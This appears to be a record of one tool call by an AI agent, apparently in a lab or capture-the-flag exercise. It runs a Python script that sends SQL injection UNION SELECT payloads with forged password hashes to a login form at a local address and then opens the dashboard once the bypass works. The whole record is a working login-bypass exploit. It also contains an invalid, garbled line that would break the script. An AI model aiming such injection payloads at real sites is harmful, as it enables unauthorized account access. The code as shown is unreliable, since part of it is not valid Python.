# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\npw='zzz'\nvals={\n 'sha1':hashlib.sha1(pw.encode()).hexdigest(),\n 'md5':hashlib.md5(pw.encode()).hexdigest(),\n 'md5upper':hashlib.md5(pw.encode()).hexdigest().upper(),\n 'crc32':str(hashlib.util? if False else 0),\n}\ndel vals['crc32']\nimport zlib\nvals['crc32']=str(zlib.crc32(pw.encode()))\nfor name,v in vals.items():\n    cj=http.cookiejar.CookieJar()\n    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n    u=f\"xxx' UNION SELECT '{v}'-- -\"\n    data=urllib.parse.urlencode({'username':u,'password':pw,'submit':'submit'}).encode()\n    r=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    b=r.read().decode()\n    print(name,v[:12],'-\u003e',b)\n    if 'Success' in b:\n        r2=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n        print('DASH OK',r2.status,len(r2.read()))\n        break\nEOF","timeout":60},"identifier":"union_sha1_test"}
```

